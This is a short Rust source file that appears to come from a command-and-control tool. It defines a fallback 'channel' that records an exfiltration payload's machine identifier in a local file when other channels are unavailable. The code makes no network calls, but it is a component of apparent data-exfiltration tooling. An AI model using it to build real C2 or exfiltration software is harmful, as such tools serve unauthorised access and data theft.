use std::path::PathBuf;
use crate::{C2::c2_manager::{Channel, ChannelError, ExfilPayload}};
use crate::Helper;

pub struct Fallback {
    pub path: PathBuf,
}

impl Fallback {
    pub fn new(path: PathBuf) -> Self {
        Fallback { path }
    }

    fn save_file(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        let file = match Helper::files_io::fallback_file() {
            Some(p) => p,
            None => return Err(ChannelError::InvalidConfig),
        };
        let message = format!("{}\n", p.machine_identifier, );

        std::fs::write(&file, message).map_err(|_| ChannelError::InvalidConfig)
    }
}

impl Channel for Fallback {
    fn name(&self) -> &'static str { "fallback" }

    fn validate(&self) -> Result<(), ChannelError> {
        if self.path.as_os_str().is_empty() { return Err(ChannelError::InvalidConfig); }
        if !self.path.is_absolute() { return Err(ChannelError::InvalidConfig); }
        if self.path.file_name().is_none() { return Err(ChannelError::InvalidConfig); }
        Ok(())
    }

    fn send(&self, p: &ExfilPayload) -> Result<(), ChannelError> {
        self.save_file(p)
    }
}